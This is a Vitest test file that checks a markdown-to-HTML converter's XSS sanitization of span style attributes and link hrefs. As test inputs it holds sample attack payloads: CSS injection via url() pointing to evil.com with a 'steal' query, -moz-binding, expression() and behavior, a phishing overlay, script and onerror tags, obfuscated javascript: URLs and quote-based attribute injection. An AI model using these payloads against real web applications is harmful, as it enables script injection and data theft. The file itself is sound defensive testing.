import { describe, it, expect } from 'vitest';

/**
 * Tests for markdownConverter span style sanitization (XSS prevention)
 *
 * These tests verify that:
 * 1. Legitimate font-size and line-height styles survive conversion
 * 2. Malicious CSS properties are stripped / HTML-escaped
 * 3. CSS injection vectors (expression, url, -moz-binding) are blocked
 * 4. UI redress attacks (position, z-index) are blocked
 */

// We import the function under test
// Note: markdownToHtml is the primary XSS surface
import { markdownToHtml } from '@/utils/markdownConverter';

describe('markdownToHtml: span style sanitization', () => {
  // ── Legitimate styles should pass ──

  it('should preserve font-size with px', () => {
    const input = '<span style="font-size: 18px">Hello</span>';
    const result = markdownToHtml(input);
    expect(result).toContain('<span style="font-size: 18px">');
    expect(result).toContain('Hello');
    expect(result).toContain('</span>');
  });

  it('should preserve font-size with em', () => {
    const input = '<span style="font-size: 1.5em">Hello</span>';
    const result = markdownToHtml(input);
    expect(result).toContain('<span style="font-size: 1.5em">');
  });

  it('should preserve font-size with rem', () => {
    const input = '<span style="font-size: 1.2rem">Hello</span>';
    const result = markdownToHtml(input);
    expect(result).toContain('<span style="font-size: 1.2rem">');
  });

  it('should preserve line-height numeric', () => {
    const input = '<span style="line-height: 1.5">Hello</span>';
    const result = markdownToHtml(input);
    expect(result).toContain('<span style="line-height: 1.5">');
  });

  it('should preserve line-height with px', () => {
    const input = '<span style="line-height: 24px">Hello</span>';
    const result = markdownToHtml(input);
    expect(result).toContain('<span style="line-height: 24px">');
  });

  it('should preserve combined font-size and line-height', () => {
    const input = '<span style="font-size: 16px; line-height: 1.6">Hello</span>';
    const result = markdownToHtml(input);
    expect(result).toContain('font-size: 16px');
    expect(result).toContain('line-height: 1.6');
  });

  // ── Malicious styles should be BLOCKED ──

  it('should block background-image url() injection', () => {
    const input = '<span style="background-image: url(https://evil.com/steal?data=1)">Hello</span>';
    const result = markdownToHtml(input);
    // The span should be HTML-escaped (not rendered as real HTML)
    expect(result).not.toContain('<span style="background-image');
    expect(result).toContain('&lt;span');
  });

  it('should block position:fixed overlay attack', () => {
    const input = '<span style="position: fixed; top: 0; left: 0; width: 100%; height: 100%; z-index: 9999; background: red">PHISHING OVERLAY</span>';
    const result = markdownToHtml(input);
    expect(result).not.toContain('<span style="position');
    expect(result).toContain('&lt;span');
  });

  it('should block expression() CSS injection (IE)', () => {
    const input = '<span style="width: expression(alert(1))">Hello</span>';
    const result = markdownToHtml(input);
    // Span must NOT be rendered as active HTML
    expect(result).not.toContain('<span style="width: expression');
    // Span must be escaped to plain text
    expect(result).toContain('&lt;span');
  });

  it('should block -moz-binding CSS injection', () => {
    const input = '<span style="-moz-binding: url(https://evil.com/xss.xml#xss)">Hello</span>';
    const result = markdownToHtml(input);
    expect(result).not.toContain('<span style="-moz-binding');
    expect(result).toContain('&lt;span');
  });

  it('should block behavior CSS injection (IE)', () => {
    const input = '<span style="behavior: url(xss.htc)">Hello</span>';
    const result = markdownToHtml(input);
    expect(result).not.toContain('<span style="behavior');
    expect(result).toContain('&lt;span');
  });

  it('should strip disallowed properties but keep allowed ones', () => {
    const input = '<span style="font-size: 18px; color: red; position: absolute">Hello</span>';
    const result = markdownToHtml(input);
    // font-size should survive, color and position should be stripped
    expect(result).toContain('font-size: 18px');
    expect(result).not.toContain('color');
    expect(result).not.toContain('position');
  });

  it('should block display:none (content hiding)', () => {
    const input = '<span style="display: none">hidden evil content</span>';
    const result = markdownToHtml(input);
    expect(result).not.toContain('<span style="display');
    expect(result).toContain('&lt;span');
  });

  // ── Edge cases ──

  it('should handle empty style attribute', () => {
    const input = '<span style="">Hello</span>';
    const result = markdownToHtml(input);
    // Empty style → not protected → gets escaped
    expect(result).toContain('&lt;span');
  });

  it('should handle normal markdown without spans', () => {
    const input = '**bold** and *italic*';
    const result = markdownToHtml(input);
    expect(result).toContain('<b>bold</b>');
    expect(result).toContain('<i>italic</i>');
  });

  it('should handle script tags (always escaped)', () => {
    const input = '<script>alert("xss")</script>';
    const result = markdownToHtml(input);
    expect(result).toContain('&lt;script&gt;');
    expect(result).not.toContain('<script>');
  });

  it('should handle img onerror (always escaped)', () => {
    const input = '<img src=x onerror=alert(1)>';
    const result = markdownToHtml(input);
    expect(result).toContain('&lt;img');
    expect(result).not.toContain('<img');
  });
});

describe('markdownToHtml: link href safety', () => {
  const parseAnchors = (html: string) => {
    const doc = new DOMParser().parseFromString(`<div>${html}</div>`, 'text/html');
    return Array.from(doc.querySelectorAll('a'));
  };

  it('renders a javascript: markdown link as plain text without an anchor', () => {
    const result = markdownToHtml('[click me](javascript:alert(1))');
    expect(parseAnchors(result)).toHaveLength(0);
    expect(result).toContain('click me');
    expect(result).not.toContain('javascript:');
  });

  it('renders data: and obfuscated javascript: links as plain text', () => {
    for (const url of ['data:text/html,x', 'JaVaScRiPt:alert(1)', 'java\tscript:alert(1)', ' javascript:alert(1)']) {
      expect(parseAnchors(markdownToHtml(`[t](${url})`))).toHaveLength(0);
    }
  });

  it('keeps a quote in a markdown link url inside the href attribute', () => {
    const result = markdownToHtml('[x](https://a"onmouseover=alert(1))');
    const anchors = parseAnchors(result);
    expect(anchors).toHaveLength(1);
    expect(anchors[0].hasAttribute('onmouseover')).toBe(false);
  });

  it('stops a bare url at a quote so no attribute is injected', () => {
    const result = markdownToHtml('see https://a"onmouseover=alert(1) now');
    const anchors = parseAnchors(result);
    expect(anchors).toHaveLength(1);
    expect(anchors[0].hasAttribute('onmouseover')).toBe(false);
    expect(anchors[0].getAttribute('href')).toBe('https://a');
  });

  it('still renders http, https and mailto markdown links', () => {
    const anchors = parseAnchors(
      markdownToHtml('[a](https://example.com) [b](http://example.com) [c](mailto:me@example.com)'),
    );
    expect(anchors.map((a) => a.getAttribute('href'))).toEqual([
      'https://example.com',
      'http://example.com',
      'mailto:me@example.com',
    ]);
  });
});
